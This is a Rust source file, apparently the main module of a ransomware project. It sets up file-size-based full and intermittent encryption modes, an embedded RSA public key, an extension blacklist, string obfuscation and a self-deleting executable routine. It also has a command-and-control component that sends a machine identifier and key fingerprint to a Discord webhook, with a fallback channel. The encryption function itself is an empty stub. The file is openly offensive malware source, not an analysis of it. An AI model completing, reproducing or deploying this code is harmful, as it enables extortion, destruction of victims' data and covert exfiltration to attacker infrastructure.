// #![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window)
mod c2;
mod pkg;

use crate::c2::c2_manager::{C2, ExfilPayload};
use crate::c2::discord::{DiscordWebhook , DiscordChannel};
use crate::c2::fallback::Fallback;
// use fluxencrypt::{env, keys::private_key};
use rand;
use rust_code_obfuscator::obfuscate_string;
use std::path::{Path, PathBuf};
use zeroize::Zeroize;
// use fluxencrypt::{Config, HybridCipher, env};
// use fluxencrypt::keys::{KeyPair, private_key, public_key};

include!(concat!(env!("OUT_DIR"), "/rsa_pub.rs"));

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EncryptionMode {
    Full,               // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
    Invalid,
}

impl EncryptionMode {
    fn get(file: PathBuf) -> Self {
        let metadata = match std::fs::metadata(&file) {
            Ok(metadata) => metadata,
            Err(_) => return Self::Invalid,
        };

        let file_size_mb = metadata.len() / (1024 * 1024);

        match file_size_mb {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }

    // fn block_size(&self,) -> usize {
    //     match self {
    //         Self::Full => 1024,
    //         Self::PartialSmallChunks => 4096,
    //         Self::PartialLargeChunks => ,
    //         Self::Invalid => 0,
    //     }
    // }
}


struct Destroyer {
    public_key: &'static str,
    black_list_extensions: Vec<String>,
    encrypted_key_path: PathBuf,
    file_extension: String,
}

impl Destroyer {
    fn new(public_key: &'static str, encrypted_key_path: PathBuf , file_extension: String) -> Result<Destroyer, String> {
        Ok(Destroyer {
            public_key,
            black_list_extensions: pkg::black_list(),
            encrypted_key_path,
            file_extension
        })
    }

    fn already_effected() -> bool {
        false
    }

    fn self_removing() -> Result<(), String> {
        let current_exe = std::env::current_exe().map_err(|e| format!("Cannot find current executable: {e}"))?;
        std::fs::remove_file(&current_exe).map_err(|e| format!("Cannot remove executable: {e}"))?;
        std::process::exit(1);
    }

    fn should_encrypt(path: &Path, blacklist: &[String]) -> bool {
        let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
            return true; // no extension → treat as data file (optional)
        };
        let ext = format!(".{}", ext.to_lowercase());
        !blacklist.iter().any(|b| b == &ext)
    }

    fn encrypt(&self , file : PathBuf) -> Result<(), String> {

        Ok(())
    }

    fn send_to_c2(
        machine_identifier: String,
        encryption_key_fingerprint: String,
    ) -> Option<()> {
        let mut payload = ExfilPayload {
            machine_identifier,
            encryption_key_fingerprint,
        };

        let mut c2 = C2::new();
        let mut url = pkg::webhook_url();
        if !url.is_empty() {
            c2 = c2.with(Box::new(DiscordChannel { url: url.clone() }));
        }
        if let Some(path) = pkg::fallback_path() {
            c2 = c2.fallback(Box::new(Fallback { path }));
        }

        let result = c2.send(&payload);

        c2.destroy();
        payload.destroy();
        url.zeroize();

        result
    }

}
fn main() -> Result<(), String> {
    let public_key = rsa_public_key();

    

    Destroyer::send_to_c2(pkg::random_hex(20), pkg::random_hex(20));
    std::thread::sleep(std::time::Duration::from_secs(5));
    Ok(())
}
